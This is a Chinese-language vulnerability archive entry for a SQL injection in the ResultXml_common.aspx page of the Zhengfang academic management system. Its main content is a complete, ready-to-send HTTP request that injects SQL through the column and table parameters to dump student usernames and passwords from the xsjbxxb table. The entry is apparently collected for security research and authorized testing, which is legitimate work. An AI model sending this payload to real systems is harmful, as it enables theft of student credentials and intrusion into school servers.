---
title: 正方教务管理系统ResultXml_common.aspx-SQL注入
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 正方教务管理系统
published: '2021-01-19'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2021-1966.html
biupoc_url: https://poc.biu.life/ti/rTX90zUzWNKKjTq0xSPieDs3Xw0B02hmT7qDk2jXCHXalEoEbCdu9y-Ia7HnyLWutsYSWhszeJ0un-bK3PjjKa_Vb1F7RZpbr3r1b3yEmQ2hgg
references:
- https://www.ddpoc.com/DVB-2021-1966.html
---

# 正方教务管理系统ResultXml_common.aspx-SQL注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rTX90zUzWNKKjTq0xSPieDs3Xw0B02hmT7qDk2jXCHXalEoEbCdu9y-Ia7HnyLWutsYSWhszeJ0un-bK3PjjKa_Vb1F7RZpbr3r1b3yEmQ2hgg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：正方教务管理系统
- **收录日期**：2021-01-19
- **PoC 状态**：Public

## 描述

【漏洞对象】正方教务管理系统 【漏洞描述】正方教务管理系统的ResultXml_common.aspx文件存在SQL注入漏洞，可造成信息数据泄露，攻击者可利用该漏洞执行SQL指令，甚至入侵服务器。

## PoC

```http
GET /ResultXml_common.aspx?k=%&column='[username='||xh||']['||'passwd='||mm||']'&table=xsjbxxb+where+rownum<=10--+ HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Cookie: JSESSIONID=098DD6A1CCA0D3EE9CB8484C62B413E4; route=a7dcef3bb2d661a0ccea768068853fda
Testhead: TestValue
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36
```

独立文件：[`pocs/2021/2021_正方教务管理系统resultxml-common-aspx-sql注入.http`](../../pocs/2021/2021_正方教务管理系统resultxml-common-aspx-sql注入.http)


## 参考链接

- https://www.ddpoc.com/DVB-2021-1966.html
